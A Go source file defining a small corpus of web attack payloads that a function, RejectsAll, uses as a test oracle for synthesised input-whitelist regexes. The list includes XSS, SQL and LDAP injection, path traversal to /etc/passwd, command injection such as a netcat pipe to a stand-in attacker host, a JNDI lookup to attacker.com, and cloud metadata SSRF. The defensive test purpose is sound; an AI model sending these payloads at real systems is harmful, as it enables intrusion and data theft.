package inference

import "regexp"

// AttackCorpus is a small, class-diverse set of canonical WAF-bypass payloads.
// It is the soundness oracle for the synthesiser: a whitelist constraint
// derived from legitimate values for a structured field must reject every entry
// here. The list is deliberately short — one representative shape per attack
// class — because adding more of the same shape rarely buys extra
// discrimination.
//
// Note this is a one-directional check. Free-text fields (search queries,
// comments) carry no learnable structure, so no positive-only whitelist can
// both accept all of their training data and reject these payloads; for those
// the corpus is expected to leak and the defence falls to length bounds plus
// global attack rules. RejectsAll is therefore an invariant asserted in tests
// over structured fixtures, not a runtime gate that rewrites output.
var AttackCorpus = []string{
	// Cross-site scripting.
	`<script>alert(1)</script>`,
	`<img src=x onerror=alert(1)>`,
	`javascript:alert(1)`,
	// SQL injection.
	`' OR '1'='1`,
	`1'; DROP TABLE users--`,
	`admin'--`,
	// Path traversal — raw, percent-encoded, double-encoded, and overlong-UTF8
	// slash variants, the canonical decoder-bypass shapes.
	`../../etc/passwd`,
	`..\..\windows\system32`,
	`%2e%2e%2fetc%2fpasswd`,
	`%252e%252e%252fetc%252fpasswd`,
	`..%c0%afetc/passwd`,
	// OS command injection.
	`; cat /etc/passwd`,
	`| nc attacker 4444`,
	`$(whoami)`,
	"`id`",
	// Template / expression / JNDI injection.
	`${jndi:ldap://attacker.com/x}`,
	`{{7*7}}`,
	// Server-side request forgery.
	`http://169.254.169.254/`,
	`file:///etc/passwd`,
	// CRLF header / response splitting.
	"foo\r\nSet-Cookie: sid=evil",
	"x\r\nLocation: http://evil/",
	// NUL-byte extension truncation.
	"shell.php\x00.png",
	// XML external entity.
	`<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>`,
	// NoSQL / operator injection.
	`{"$ne": null}`,
	// LDAP injection.
	`*)(uid=*))(|(uid=*`,
	// Homoglyph / IDN spoofing — leading Cyrillic 'а' (U+0430) masquerading as
	// ASCII 'a'; a value that looks Latin but isn't.
	"аdmin",
}

// RejectsAll reports whether the anchored regex rejects every payload in
// AttackCorpus. A false return means the constraint is permissive enough to let
// at least one canonical attack through.
func RejectsAll(anchoredRegex string) bool {
	re, err := regexp.Compile(anchoredRegex)
	if err != nil {
		return false
	}
	for _, p := range AttackCorpus {
		if re.MatchString(p) {
			return false
		}
	}
	return true
}
